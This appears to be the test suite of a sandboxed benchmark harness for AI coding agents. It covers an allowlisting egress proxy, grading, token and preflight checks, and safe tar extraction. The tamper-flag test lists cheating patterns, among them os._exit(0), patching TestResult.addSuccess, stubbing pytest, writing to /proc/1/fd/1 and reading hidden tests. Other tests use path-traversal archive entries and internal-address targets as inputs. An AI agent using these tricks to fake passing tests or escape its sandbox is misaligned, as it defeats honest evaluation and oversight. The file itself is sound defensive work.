import contextlib
import dataclasses
import importlib.util
import io
import itertools
import json
import os
import re
import shutil
import socket
import ssl
import subprocess
import sys
import tarfile
import tempfile
import time
import unittest
import venv
from collections import Counter
from pathlib import Path
from unittest import mock

from bench import grade, images, trial
from bench.arm import load_arm
from bench.egress import proxy
from bench.errors import BenchError, UnsafePathError
from bench.paths import REPO_ROOT, tree_sha256
from bench.runners import claude_code
from bench.sandbox import safe_extract
from bench.task import load_task


def _load_container_script(name):
    path = REPO_ROOT / "bench" / "container" / f"{name}.py"
    spec = importlib.util.spec_from_file_location(f"container_{name}", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _hello(host: str | None) -> bytes:
    """A real TLS ClientHello from Python's ssl module, as records."""
    ctx = ssl.create_default_context()
    if host is None:
        ctx.check_hostname = False
    obj = ctx.wrap_bio(ssl.MemoryBIO(), out := ssl.MemoryBIO(), server_hostname=host)
    with contextlib.suppress(ssl.SSLWantReadError):
        obj.do_handshake()
    return out.read()


def _records(msg: bytes, size: int = 16384) -> bytes:
    return b"".join(
        b"\x16\x03\x01" + len(msg[i : i + size]).to_bytes(2, "big") + msg[i : i + size]
        for i in range(0, len(msg), size)
    )


def _with_extension(records: bytes, ext_type: int, data: bytes) -> bytes:
    """Append one extension to a ClientHello and re-frame it."""
    body = proxy.client_hello(records)
    pos = 34
    pos += 1 + body[pos]
    pos += 2 + int.from_bytes(body[pos : pos + 2], "big")
    pos += 1 + body[pos]
    exts = body[pos + 2 :] + ext_type.to_bytes(2, "big") + len(data).to_bytes(2, "big") + data
    body = body[:pos] + len(exts).to_bytes(2, "big") + exts
    return _records(b"\x01" + len(body).to_bytes(3, "big") + body)


class ProxyTests(unittest.TestCase):
    allow = frozenset({"api.anthropic.com"})

    def test_denied_requests_never_echo_untrusted_input_to_docker_logs(self):
        token = "private-canary"
        for request in (
            f"{token} / HTTP/1.1",
            f"CONNECT {token} HTTP/1.1",
            f"CONNECT {token}.example:443 HTTP/1.1",
            f"CONNECT {token}:² HTTP/1.1",
            f"CONNECT {token}:" + "9" * 5000 + " HTTP/1.1",
        ):
            sock = mock.Mock()
            sock.recv.return_value = (request + "\r\n\r\n").encode("latin-1")
            with mock.patch("sys.stdout", new_callable=io.StringIO) as log:
                proxy.Handler(sock, ("192.0.2.1", 1000), None)
            event = json.loads(log.getvalue())
            self.assertEqual(event["event"], "deny")
            self.assertNotIn(token, log.getvalue())
            self.assertEqual(set(event), {"ts", "event", "client", "reason"})
            self.assertIn(sock.sendall.call_args.args[0].split()[1], (b"403", b"405"))

    def test_sni_must_be_the_connect_host(self):
        good = _hello("api.anthropic.com")
        self.assertEqual(proxy.server_name(proxy.client_hello(good)), "api.anthropic.com")
        body = proxy.client_hello(good)
        split = _records(b"\x01" + len(body).to_bytes(3, "big") + body, 100)
        self.assertEqual(proxy.server_name(proxy.client_hello(split)), "api.anthropic.com")
        for cut in (0, 4, 5, 60, len(good) - 1):
            with self.assertRaises(proxy.NeedMore):
                proxy.client_hello(good[:cut])
        cases = {
            "no SNI": _hello(None),
            "ECH": _with_extension(good, proxy.EXT_ECH, b"\x00" * 8),
            "second SNI extension": _with_extension(good, proxy.EXT_SNI, b"\x00\x00"),
        }
        for what, data in cases.items():
            with self.subTest(what), self.assertRaises(ValueError):
                proxy.server_name(proxy.client_hello(data))
        for junk in (b"GET / HTTP/1.1\r\n\r\n", b"\x16\x03\x01\x00\x04\x02\x00\x00\x00"):
            with self.assertRaises(ValueError):
                proxy.client_hello(junk)
        huge = b"\x01" + (proxy.MAX_HELLO + 1).to_bytes(3, "big")
        with self.assertRaises(ValueError):
            proxy.client_hello(_records(huge))

    def test_sni_refuses_odd_name_lists_and_every_encrypted_name_code_point(self):
        def sni(*entries: tuple[int, bytes]) -> bytes:
            lst = b"".join(bytes([k]) + len(n).to_bytes(2, "big") + n for k, n in entries)
            return len(lst).to_bytes(2, "big") + lst

        bare = _hello(None)
        cases = {
            "two names": _with_extension(
                bare, proxy.EXT_SNI, sni((0, b"api.anthropic.com"), (0, b"example.com"))
            ),
            "a non-host_name type": _with_extension(bare, proxy.EXT_SNI, sni((1, b"x"))),
        }
        good = _hello("api.anthropic.com")
        for code in (0xFD00, 0xFE08, 0xFE0A, 0xFE0C, 0xFE0D, 0xFFCE, 0xFF02):
            cases[f"extension {code:#06x}"] = _with_extension(good, code, b"\x00")
        for what, data in cases.items():
            with self.subTest(what), self.assertRaises(ValueError):
                proxy.server_name(proxy.client_hello(data))
        for code in (0xFD00, 0xFFCE, 0xFE0A):
            with self.assertRaises(proxy.EncryptedHello):
                proxy.server_name(proxy.client_hello(_with_extension(good, code, b"\x00")))

    def test_a_trickled_client_hello_hits_the_overall_deadline(self):
        handler = proxy.Handler.__new__(proxy.Handler)
        handler.request = mock.Mock()
        trickle = itertools.chain([b"\x16\x03\x01\x40\x00\x01"], itertools.repeat(b"\x00"))
        handler.request.recv.side_effect = lambda _n: next(trickle)  # a valid start, then drips
        clock = iter(range(0, 10_000, 5))
        with mock.patch.object(proxy.time, "monotonic", side_effect=lambda: next(clock)):
            _, why = handler._client_hello(b"", "api.anthropic.com")
        self.assertEqual(why, "no-client-hello")
        self.assertLessEqual(handler.request.recv.call_count, proxy.HELLO_DEADLINE_S // 5 + 1)

    def _tunnel(self, after_connect: bytes) -> tuple[list[dict], mock.Mock]:
        """Run one CONNECT to the allowed host; return the log and the (mock) upstream."""
        sock = mock.Mock()
        sock.recv.side_effect = [
            b"CONNECT api.anthropic.com:443 HTTP/1.1\r\n\r\n",
            after_connect,
            b"",
        ]
        upstream = mock.Mock()
        upstream.getpeername.return_value = ("160.79.104.10", 443)
        with (
            mock.patch.object(proxy, "public_addresses", return_value=(["160.79.104.10"], None)),
            mock.patch.object(proxy.socket, "create_connection", return_value=upstream),
            mock.patch.object(proxy.Handler, "_relay", return_value=(0, 0)),
            mock.patch.object(proxy.Handler, "allow", self.allow),
            mock.patch("sys.stdout", new_callable=io.StringIO) as log,
        ):
            proxy.Handler(sock, ("192.0.2.1", 1000), None)
        return [json.loads(x) for x in log.getvalue().splitlines()], upstream

    def test_tunnel_refuses_other_server_names_before_reaching_upstream(self):
        for data, why in (
            (_hello("example.com"), "sni-mismatch"),
            (_hello(None), "bad-sni"),
            (_with_extension(_hello("api.anthropic.com"), proxy.EXT_ECH, b"\x00"), "ech"),
            (b"GET / HTTP/1.1\r\nHost: api.anthropic.com\r\n\r\n", "not-tls-client-hello"),
            (b"", "no-client-hello"),
        ):
            with self.subTest(why):
                events, upstream = self._tunnel(data)
                self.assertEqual(events[-1]["reason"], why)
                self.assertNotIn("example.com", json.dumps(events))
                upstream.sendall.assert_not_called()
        good = _hello("api.anthropic.com")
        events, upstream = self._tunnel(good)
        self.assertEqual([e["event"] for e in events], ["allow", "close"])
        upstream.sendall.assert_called_once_with(good)

    def test_decide(self):
        self.assertIsNone(proxy.decide("api.anthropic.com:443", self.allow)[2])
        self.assertIsNone(proxy.decide("API.Anthropic.com.:443", self.allow)[2])
        for target, why in [
            ("example.com:443", "not-allowlisted"),
            ("api.anthropic.com:80", "port-not-443"),
            ("1.1.1.1:443", "ip-literal"),
            ("[::1]:443", "ip-literal"),
            ("api.anthropic.com", "bad-target"),
            ("bad_host!:443", "bad-hostname"),
        ]:
            self.assertEqual(proxy.decide(target, self.allow)[2], why, target)

    def _resolve(self, addrs):
        infos = [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (a, 443)) for a in addrs]
        with mock.patch.object(proxy.socket, "getaddrinfo", return_value=infos):
            return proxy.public_addresses("x.example")

    def test_only_public_addresses(self):
        self.assertEqual(self._resolve(["160.79.104.10"]), (["160.79.104.10"], None))
        for bad in (
            "127.0.0.1",
            "10.1.2.3",
            "192.168.65.254",
            "172.17.0.1",
            "169.254.169.254",
            "100.64.0.1",
            "0.0.0.0",  # noqa: S104 - an address to refuse, not a bind
        ):
            addrs, why = self._resolve(["160.79.104.10", bad])
            self.assertEqual(addrs, [], bad)
            self.assertIn("non-public", why)


class GradeTests(unittest.TestCase):
    task = load_task(REPO_ROOT / "tasks" / "starter" / "hello")

    def test_matches(self):
        self.assertTrue(grade.matches("hidden.test_greet", "hidden.test_greet.G.test_a"))
        self.assertTrue(grade.matches("tests/", "tests/test_x.py::t"))
        self.assertFalse(grade.matches("hidden.test_greet", "hidden.test_greeting.G.t"))

    def test_score(self):
        tests = {
            "hidden.test_greet.G.a": "pass",
            "hidden.test_greet.G.b": "pass",
            "tests.test_farewell.F.c": "pass",
        }
        s = grade.grade_result(self.task, {"apply": "ok", "tests": tests})
        self.assertTrue(s["resolved"])
        s = grade.grade_result(
            self.task, {"apply": "ok", "tests": {**tests, "hidden.test_greet.G.b": "fail"}}
        )
        self.assertFalse(s["resolved"])
        self.assertEqual(s["tests_passed"], 0.5)
        self.assertFalse(
            grade.grade_result(self.task, {"apply": "failed", "tests": tests})["resolved"]
        )
        self.assertFalse(
            grade.grade_result(
                self.task, {"apply": "ok", "tests": {"hidden.test_greet.G.a": "pass"}}
            )["resolved"]
        )  # pass-to-pass missing

    def test_unreached_tests_count_against_tests_passed(self):
        task = dataclasses.replace(
            self.task,
            grade=dataclasses.replace(self.task.grade, fail_to_pass=("t.py::a", "t.py::b", "u.py")),
        )
        s = grade.grade_result(task, {"apply": "ok", "tests": {"t.py::a": "pass"}})
        self.assertEqual(s["tests_passed"], round(1 / 3, 4))
        self.assertEqual(
            grade.grade_result(task, {"apply": "ok", "tests": {}})["tests_passed"], 0.0
        )

    def test_grade_features(self):
        task = dataclasses.replace(
            self.task,
            grade=dataclasses.replace(
                self.task.grade,
                features=(
                    ("core", ("t.py::a", "t.py::b")),
                    ("param", ("t.py::p",)),
                    ("lost", ("t.py::never",)),
                    ("spaced", ("t.py::s[1 MB-<lambda>]",)),
                ),
            ),
        )
        tests = {
            "t.py::a": "pass",
            "t.py::b": "pass",
            "t.py::p[1]": "pass",
            "t.py::p[2]": "fail",
            "t.py::pq": "fail",  # not a match for t.py::p: no separator after the prefix
            "t.py::s[1 MB-<lambda>]": "pass",
            "hidden.test_greet.G.a": "pass",
        }
        f = grade.grade_result(task, {"apply": "ok", "tests": tests})["features"]
        self.assertEqual((f["total"], f["accepted"], f["score"]), (4, 2, 0.5))
        self.assertEqual(f["failed"], ["param", "lost"])
        tests["t.py::p[2]"] = "pass"
        self.assertEqual(
            grade.grade_result(task, {"apply": "ok", "tests": tests})["features"]["accepted"], 3
        )
        self.assertNotIn("features", grade.grade_result(self.task, {"apply": "ok", "tests": tests}))

    def test_parse_claim(self):
        cases = {
            "Done.\nBENCH-CLAIM: complete": "complete",
            "Done.\n\n`BENCH-CLAIM: incomplete`\n": "incomplete",
            "**BENCH-CLAIM: Complete**": "complete",
            "BENCH-CLAIM: complete\n...later I found a bug.\nBENCH-CLAIM: incomplete": "incomplete",
            "BENCH-CLAIM: complete, mostly": "missing",
            "I will print BENCH-CLAIM: complete when done": "missing",
            "BENCH-CLAIM: done": "missing",
            "": "missing",
            None: "missing",
            42: "missing",
        }
        for text, want in cases.items():
            self.assertEqual(grade.parse_claim(text), want, text)
        self.assertIn("BENCH-CLAIM: complete", trial.render_prompt(mock.Mock(invoke=""), self.task))

    def test_index_matches_like_a_scan(self):
        ids = ["a", "a.b", "a.b.c", "a.bc", "a-1", "a[x]", "ab", "b.a", "a/b", "a:b"]
        index = grade.TestIndex(dict.fromkeys(ids, "pass"))
        for sel in ["a", "a.", "a.b", "a[", "b", "a/", "a:", "z", "a.bc"]:
            self.assertEqual(index.find(sel), sorted(t for t in ids if grade.matches(sel, t)), sel)

    def test_validation_checks_every_try_and_every_test(self):
        from bench import validate

        def out(resolved, f2p=None, p2p=None):
            def side(failed):
                failed = failed or {}
                return {"total": 3, "passed": 3 - len(failed), "unmatched_selectors": [],
                        "failed": sorted(failed), "failed_statuses": failed}  # fmt: skip

            g = {"resolved": resolved, "tests_passed": 1.0, "apply": "ok", "timed_out": False,
                 "fail_to_pass": side(f2p), "pass_to_pass": side(p2p)}  # fmt: skip
            return {"grade": g}

        untouched = out(False, f2p={"a": "fail", "b": "fail", "c": "fail"})
        cases = (
            ([out(True), out(True)], True, True),
            ([out(True), out(False, f2p={"a": "fail"})], False, False),
            ([out(False, p2p={"x": "fail"}), out(False, p2p={"y": "error"})], False, False),
        )
        with tempfile.TemporaryDirectory() as td:
            task = mock.Mock(ref="s/t", suite="s", id="t", solution_dir=Path(td))
            (Path(td) / "solution.patch").write_bytes(b"")
            for runs, passes, steady in cases:
                trials = mock.Mock()
                trials.return_value.grade_only.side_effect = [*runs, untouched]
                with (
                    mock.patch.object(validate, "Trial", trials),
                    mock.patch.object(validate, "load_arm"),
                    mock.patch.object(validate, "REPO_ROOT", Path(td)),
                    contextlib.redirect_stdout(io.StringIO()),
                ):
                    results = validate.validate(task, tries=2)["results"]
                self.assertEqual(
                    (results["reference_passes"], results["no_flakes"]), (passes, steady)
                )
                self.assertTrue(results["untouched_fails"])

    def test_feature_file_is_validated(self):
        root = Path(tempfile.mkdtemp()) / "hello"
        shutil.copytree(REPO_ROOT / "tasks" / "starter" / "hello", root)
        doc = (root / "task.yaml").read_text()
        (root / "task.yaml").write_text(
            doc.replace("  timeout_s:", "  features: f.json\n  timeout_s:")
        )
        good = {"features": {"c01": ["hidden.test_greet"], "c02": ["t.py::s[1 MB-<lambda>]"]}}
        (root / "hidden" / "f.json").write_text(json.dumps(good))
        task = load_task(root)
        self.assertEqual(task.grade.features[0], ("c01", ("hidden.test_greet",)))
        bad = [
            {"features": {}},
            {"features": {"c01": []}},
            {"features": {"c 01": ["x"]}},
            {"features": {"c01": [" x"]}},
            {"features": {"c01": ["x\ty"]}},
            {"features": {"c01": [1]}},
            {"features": {"c01": ["x"]}, "extra": 1},
            ["c01"],
        ]
        for doc in bad:
            (root / "hidden" / "f.json").write_text(json.dumps(doc))
            with self.assertRaises(BenchError, msg=doc):
                load_task(root)
        (root / "hidden" / "f.json").unlink()
        (root / "hidden" / "f.json").symlink_to(root / "spec.md")
        with self.assertRaises(BenchError):
            load_task(root)
        (root / "hidden" / "f.json").unlink()
        yaml_text = (root / "task.yaml").read_text()
        (root / "task.yaml").write_text(yaml_text.replace("f.json", "../spec.md"))
        with self.assertRaises(BenchError):
            load_task(root)

    def test_tamper_flags(self):
        flags = grade.tamper_flags(
            self.task,
            "M\0tests/test_farewell.py\0D\0tests/test_x.py\0",
            "+++ b/x\n+    @pytest.mark.skip\n",
        )
        self.assertEqual(len(flags), 4)
        self.assertEqual(grade.tamper_flags(self.task, "M\0hello.py\0", "+x = 1\n"), [])
        # A new test the agent wrote is not tampering; grading removes it anyway.
        added = "A\0tests/test_new.py\0M\0hello.py\0"
        self.assertEqual(grade.tamper_flags(self.task, added, "+def test_x(): pass\n"), [])
        self.assertEqual(grade.protected_additions(self.task, added), ["tests/test_new.py"])
        renamed = "R100\0tests/test_farewell.py\0other.py\0"
        self.assertEqual(len(grade.tamper_flags(self.task, renamed, "")), 1)

    def test_nul_status_and_tamper_signals(self):
        paths = "R091\0tests/tést.py\0other\nfile.py\0M\0tests/tab\tname.py\0"
        self.assertEqual(
            grade.parse_name_status(paths),
            [("R", "tests/tést.py"), ("R", "other\nfile.py"), ("M", "tests/tab\tname.py")],
        )
        self.assertEqual(len(grade.tamper_flags(self.task, paths, "")), 2)
        for malformed in ("R100\0old\0", "M\0x", "A\0\0"):
            with self.assertRaises(ValueError):
                grade.parse_name_status(malformed)
        for code in (
            "import atexit",
            "os._exit(0)",
            "unittest.TestResult.addSuccess = hook",
            "sys.modules['pytest'] = stub",
            "import _pytest",
            "pytest_runtest_call = hook",
            "open('/proc/1/fd/1', 'w')",
            "os.environ['BENCH_RESULTS']",
            "/work/.bench-results.json",
            "open('/work/hidden/test_02_b.py', 'w')",
            "os.environ['BENCH_HIDDEN']",
        ):
            with self.subTest(code=code):
                self.assertTrue(grade.tamper_flags(self.task, "", "+" + code))
                self.assertFalse(grade.tamper_flags(self.task, "", "-" + code))


class ClaudeRunnerTests(unittest.TestCase):
    def test_token_file_checks(self):
        td = Path(tempfile.mkdtemp())
        p = td / "tok"
        p.write_text("sk-ant-oat01-" + "a" * 40 + "\n")
        p.chmod(0o644)
        with self.assertRaises(BenchError):
            claude_code.read_token(p)
        p.chmod(0o600)
        self.assertTrue(claude_code.read_token(p).startswith("sk-ant-oat01-"))
        p.write_text("sk-ant-api03-" + "a" * 40)
        with self.assertRaises(BenchError):
            claude_code.read_token(p)

    def test_implementation_lead_example(self):
        with tempfile.TemporaryDirectory() as td, mock.patch.dict(os.environ, {"HOME": td}):
            skill = Path(td) / ".claude" / "skills" / "implementation-lead"
            skill.mkdir(parents=True)
            (skill / "SKILL.md").write_text("test")
            token = Path(td) / "tok"
            token.write_text("sk-ant-oat01-" + "a" * 40)
            token.chmod(0o600)
            arm = load_arm(REPO_ROOT / "examples" / "arms" / "implementation-lead.yaml")
            self.assertEqual((arm.id, arm.runner), ("implementation-lead", "claude-code"))
            # M5 compares it with solo-claude at the same model and effort (DESIGN §10.1).
            self.assertEqual(arm.claude, load_arm(REPO_ROOT / "arms" / "solo-claude.yaml").claude)
            self.assertFalse(arm.uses_codex)
            self.assertEqual(arm.probes, ())
            spec = claude_code.spec(arm, token)
            self.assertEqual(spec.env["BENCH_MODEL"], "claude-opus-5-5")
            self.assertEqual(spec.env["BENCH_EFFORT"], "high")
            self.assertIn("skills/implementation-lead", spec.seed_claude)
            self.assertIn("implementation-lead skill", arm.invoke)

    def _stream(self, *events):
        return "\n".join(json.dumps(e) for e in events).encode()

    def test_bad_lines_fail_audit_but_do_not_hide_the_final_result(self):
        malformed = [
            None,
            [],
            {},
            {"type": 42},
            {"type": "system", "subtype": "init", "plugins": 1},
            {"type": "system", "subtype": "init", "skills": [{}]},
            {"type": "system", "subtype": "init", "tools": ["Bash", 1]},
            {"type": "rate_limit_event", "rate_limit_info": "wrong"},
            {"type": "rate_limit_event", "unifiedWindows": {"five_hour": []}},
            {"type": "rate_limit_event", "isUsingOverage": 0},
            {"type": "result", "modelUsage": {"m": None}},
            {"type": "result", "modelUsage": {"m": {"inputTokens": True}}},
            {"type": "result", "result": []},
            {"type": "result", "total_cost_usd": float("nan")},
        ]
        data = self._stream(
            {"type": "system", "subtype": "init", "apiKeySource": "none"}, *malformed
        )
        data += b"\ninvalid json\n" + b"x" * (claude_code.MAX_EVENT_BYTES + 20) + b"\n"
        data += self._stream({"type": "result", "result": "done"})
        summary = claude_code.summarize(io.BytesIO(data))
        self.assertEqual(summary["final_message"], "done")
        self.assertFalse(summary["audit"]["ok"])
        self.assertEqual(summary["audit"]["unparseable_lines"], len(malformed) + 2)

    def test_summarize(self):
        init = {
            "type": "system",
            "subtype": "init",
            "apiKeySource": "none",
            "skills": ["s"],
            "plugins": [{"name": "p"}],
            "tools": ["Bash", "Read"],
            "claude_code_version": "2.1.340",
        }
        rl = {
            "type": "rate_limit_event",
            "rate_limit_info": {
                "isUsingOverage": False,
                "overageStatus": "rejected",
                "unifiedWindows": {"five_hour": {"utilization": 0.1}},
            },
        }
        r1 = {"type": "result", "result": "first", "modelUsage": {"m": {"inputTokens": 1}}}
        r2 = {"type": "result", "result": "final", "modelUsage": {"m": {"inputTokens": 5}}}
        s = claude_code.summarize(self._stream(init, rl, r1, init, r2))
        self.assertTrue(s["audit"]["ok"], s["audit"])
        self.assertEqual(s["final_message"], "final")
        self.assertEqual(s["tokens"]["by_model"]["m"]["inputTokens"], 5)
        self.assertEqual(s["init"]["plugins"], ["p"])
        self.assertEqual(s["init"]["tools"], ["Bash", "Read"])
        bad = claude_code.summarize(
            self._stream(
                init,
                {**init, "apiKeySource": "ANTHROPIC_API_KEY"},
                {"type": "rate_limit_event", "rate_limit_info": {"isUsingOverage": True}},
                r2,
            )
        )
        self.assertEqual(len(bad["audit"]["problems"]), 2)

    def test_summarize_keeps_first_and_last_rate_reading(self):
        init = {"type": "system", "subtype": "init", "apiKeySource": "none"}

        def rl(five_hour, seven_day):
            windows = {
                "five_hour": {"utilization": five_hour, "resetsAt": 1700000000},
                "seven_day": {"utilization": seven_day, "resetsAt": "x" * 65},
            }
            info = {"isUsingOverage": False, "unifiedWindows": windows}
            return {"type": "rate_limit_event", "rate_limit_info": info}

        malformed = {"type": "rate_limit_event", "rate_limit_info": "wrong"}
        s = claude_code.summarize(
            self._stream(init, malformed, rl(0.12, 0.4), rl(0.3, 0.45), rl(0.57, 0.52))
        )
        self.assertEqual(
            s["usage_windows_first"]["utilization"], {"five_hour": 0.12, "seven_day": 0.4}
        )
        self.assertEqual(s["usage_windows"]["utilization"], {"five_hour": 0.57, "seven_day": 0.52})
        self.assertEqual(
            s["usage_windows"]["resets_at"], {"five_hour": 1700000000, "seven_day": None}
        )
        self.assertEqual(s["num_rate_events"], 3)
        one = claude_code.summarize(self._stream(init, rl(0.2, 0.3)))
        self.assertEqual(one["usage_windows_first"], one["usage_windows"])
        none = claude_code.summarize(self._stream(init))
        self.assertIsNone(none["usage_windows_first"])
        self.assertIsNone(none["usage_windows"])

    def test_numbers_too_large_for_a_float_are_dropped_or_malformed(self):
        # The agent can write lines into the CLI's stdout (/proc/1/fd/1), so a forged event
        # with a huge number must neither crash the parsers nor reach a float conversion.
        init = {"type": "system", "subtype": "init", "apiKeySource": "none"}
        huge = 10**400

        def rl(utilization, resets_at):
            windows = {"five_hour": {"utilization": utilization, "resetsAt": resets_at}}
            info = {"isUsingOverage": False, "unifiedWindows": windows}
            return {"type": "rate_limit_event", "rate_limit_info": info}

        def line(ev):
            return json.dumps(ev).encode()

        reading = claude_code.rate_reading(line(rl(0.5, huge)))
        self.assertEqual(reading["utilization"], {"five_hour": 0.5})
        self.assertEqual(reading["resets_at"], {"five_hour": None})
        self.assertIsNone(claude_code.rate_reading(line(rl(huge, 1700000000))))
        self.assertIsNone(claude_code.rate_reading(line(rl(float(1 << 53), 1700000000))))
        tokens = {"type": "result", "modelUsage": {"m": {"inputTokens": huge}}}
        s = claude_code.summarize(self._stream(init, rl(huge, huge), rl(0.5, huge), tokens))
        self.assertEqual(s["audit"]["unparseable_lines"], 2)
        self.assertEqual(s["usage_windows"]["utilization"], {"five_hour": 0.5})
        self.assertIsNone(s["tokens"])

    def test_interrupted_stream_keeps_last_known_usage_or_unknown(self):
        init = {"type": "system", "subtype": "init", "apiKeySource": "none"}
        partial = {"type": "assistant", "message": {"usage": {"input_tokens": 3}}}
        self.assertIsNone(claude_code.summarize(self._stream(init, partial))["tokens"])
        usage = {"type": "result", "modelUsage": {"m": {"inputTokens": 11}}}
        for fields in ({}, {"modelUsage": {}}, {"modelUsage": {"m": {}}}):
            later = {"type": "result", "result": "later", **fields}
            with self.subTest(fields=fields):
                self.assertIsNone(claude_code.summarize(self._stream(init, later))["tokens"])
                summary = claude_code.summarize(self._stream(init, usage, later, partial))
                self.assertEqual(summary["final_message"], "later")
                self.assertEqual(summary["tokens"]["by_model"]["m"]["inputTokens"], 11)
        zero = {"type": "result", "modelUsage": {"m": {"inputTokens": 0}}}
        summary = claude_code.summarize(self._stream(init, zero))
        self.assertEqual(summary["tokens"]["by_model"]["m"]["inputTokens"], 0)


class PreflightTests(unittest.TestCase):
    mod = _load_container_script("preflight")

    def test_network_probe_reuses_reachable_numeric_endpoint_and_fails_open_network(self):
        endpoint = ("192.0.2.5", 3128)
        with (
            mock.patch.dict(os.environ, {"HTTPS_PROXY": "http://proxy:3128"}),
            mock.patch.object(Path, "mkdir"),
            mock.patch.object(Path, "unlink"),
            mock.patch.object(self.mod.socket, "create_connection") as connect,
            mock.patch.object(self.mod.subprocess, "run") as run,
        ):
            connect.return_value.__enter__.return_value.getpeername.return_value = endpoint
            run.return_value = mock.Mock(
                returncode=0,
                stderr=b"",
                stdout=b"wrote-inside blocked-outside blocked-dotgit NET-OPEN",
            )
            result = self.mod.check_codex_sandbox()
            self.assertFalse(result["ok"])
            self.assertTrue(result["network_control"])
            self.assertEqual(connect.call_args.args[0], ("proxy", 3128))
            self.assertEqual(run.call_args.args[0][-2:], [endpoint[0], str(endpoint[1])])
            run.return_value.stdout = b"wrote-inside blocked-outside blocked-dotgit net-blocked"
            self.assertTrue(self.mod.check_codex_sandbox()["ok"])
            connect.side_effect = OSError("no proxy")
            with mock.patch.object(self.mod.time, "sleep"):
                result = self.mod.check_codex_sandbox()
            self.assertFalse(result["ok"])
            self.assertFalse(result["network_control"])
            self.assertNotIn("exit", result)

    def _claude(self, status):
        cp = mock.Mock(stdout=json.dumps(status).encode(), returncode=0)
        with mock.patch.object(self.mod.subprocess, "run", return_value=cp):
            return self.mod.check_claude()

    def test_claude_preflight(self):
        good = {"loggedIn": True, "authMethod": "oauth_token", "apiProvider": "firstParty"}
        self.assertTrue(self._claude(good)["ok"])
        for bad in (
            {**good, "authMethod": "api_key"},
            {**good, "apiKeySource": "x"},
            {**good, "authMethod": "claude.ai"},
            {**good, "loggedIn": False},
            {**good, "apiProvider": "bedrock"},
        ):
            self.assertFalse(self._claude(bad)["ok"], bad)

    def test_env_check(self):
        with mock.patch.dict(os.environ, {"OPENAI_API_KEY": "x"}):
            self.assertFalse(self.mod.check_env()["ok"])


class SafeExtractTests(unittest.TestCase):
    def test_rejects_extension_metadata_before_tarfile_expands_it(self):
        for kind in (
            tarfile.XHDTYPE,
            tarfile.XGLTYPE,
            tarfile.GNUTYPE_SPARSE,
            tarfile.GNUTYPE_LONGLINK,
        ):
            header = tarfile.TarInfo("extension")
            header.type = kind
            payload = b"5 x=\n" * 1024
            header.size = len(payload)
            p, out = self._tar([(header, payload), (tarfile.TarInfo("file"), None)])
            with (
                self.subTest(kind=kind),
                mock.patch("tarfile.open", side_effect=AssertionError),
                self.assertRaises(UnsafePathError),
            ):
                safe_extract(p, out)

    def test_gnu_long_names_are_bounded_and_checked_for_traversal(self):
        long_name = "nested/" + "é" * 70
        p, out = self._tar([(tarfile.TarInfo(long_name), None)])
        self.assertEqual(safe_extract(p, out), [long_name])
        self.assertTrue((out / long_name).is_file())
        for name in ("../" + long_name, "x" * 4096):
            p, out = self._tar([(tarfile.TarInfo(name), None)])
            with self.assertRaises(UnsafePathError):
                safe_extract(p, out)

    def test_incomplete_archive_or_chained_long_names_refused(self):
        p, out = self._tar([])
        header = tarfile.TarInfo("name")
        header.type = tarfile.GNUTYPE_LONGNAME
        header.size = 2
        record = header.tobuf() + b"x" + bytes(511)
        for data in (
            record * 2 + tarfile.TarInfo("file").tobuf() + bytes(1024),
            record,
            tarfile.TarInfo("file").tobuf(),
            bytes(512),
        ):
            p.write_bytes(data)
            with self.assertRaises(UnsafePathError):
                safe_extract(p, out)

    def test_member_and_path_limits_include_links_directories_and_implicit_parents(self):
        directory = tarfile.TarInfo("dir")
        directory.type = tarfile.DIRTYPE
        link = tarfile.TarInfo("link")
        link.type = tarfile.SYMTYPE
        for members in ([directory] * 3, [link] * 3, [tarfile.TarInfo("one/two/file")]):
            p, out = self._tar([(m, None) for m in members])
            with mock.patch("bench.sandbox.MAX_FILES", 2), self.assertRaises(UnsafePathError):
                safe_extract(p, out)
            self.assertFalse((out / "one").exists())
        p, out = self._tar([(tarfile.TarInfo(n), None) for n in ("dir/a", "dir/b")])
        with mock.patch("bench.sandbox.MAX_FILES", 3):
            self.assertEqual(safe_extract(p, out), ["dir/a", "dir/b"])

    def test_extreme_depth_is_rejected_before_mkdir(self):
        p, out = self._tar([(tarfile.TarInfo("d/" * 1500 + "x"), None)])
        with self.assertRaises(UnsafePathError):
            safe_extract(p, out)
        self.assertFalse((out / "d").exists())

    def _tar(self, members):
        td = Path(tempfile.mkdtemp())
        p = td / "t.tar"
        with tarfile.open(p, "w", format=tarfile.GNU_FORMAT) as tf:
            for ti, data in members:
                tf.addfile(ti, io.BytesIO(data) if data is not None else None)
        return p, td / "out"

    def test_rejects_traversal_and_drops_links(self):
        for name in ("/etc/x", "../x", "a/../../x"):
            ti = tarfile.TarInfo(name)
            ti.size = 1
            p, out = self._tar([(ti, b"x")])
            with self.assertRaises(UnsafePathError, msg=name):
                safe_extract(p, out)
        link = tarfile.TarInfo("l")
        link.type = tarfile.SYMTYPE
        link.linkname = "/etc/passwd"
        ok = tarfile.TarInfo("a/b.txt")
        ok.size = 2
        p, out = self._tar([(link, None), (ok, b"hi")])
        self.assertEqual(safe_extract(p, out), ["a/b.txt"])
        self.assertFalse((out / "l").exists())
        self.assertEqual(oct((out / "a" / "b.txt").stat().st_mode & 0o777), "0o600")


if __name__ == "__main__":
    unittest.main()


class LintTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        sys.path.insert(0, str(REPO_ROOT / "bench" / "container"))
        cls.mod = _load_container_script("lint_entry")

    def test_findings_compare_without_line_numbers(self):
        tree = Path("/work/repo")
        k = self.mod.key
        base = Counter({k(tree, "/work/repo/a.py", "F811", "Redefinition from line 3"): 1})
        patched = Counter(
            {
                k(tree, "/work/repo/a.py", "F811", "Redefinition from line 9"): 2,
                k(tree, "b.py", None, "SyntaxError"): 1,
            }
        )
        out = self.mod.compare(base, patched)
        self.assertEqual((out["base_total"], out["patched_total"], out["new_total"]), (1, 3, 2))
        self.assertEqual(out["new_by_code"], {"F811": 1, "syntax": 1})
        self.assertEqual(out["new"][0]["path"], "a.py")
        self.assertEqual(out["new"][0]["message"], "Redefinition from line N")

    def test_ruff_ignores_repo_config_and_mypy_loads_none(self):
        for flag in ("--isolated", "--no-respect-gitignore", "--ignore-noqa"):
            self.assertIn(flag, self.mod.RUFF_ARGS)
        self.assertIn("--config-file=", self.mod.MYPY_ARGS)

    def test_mypy_targets_are_packages_and_modules(self):
        root = Path(tempfile.mkdtemp())
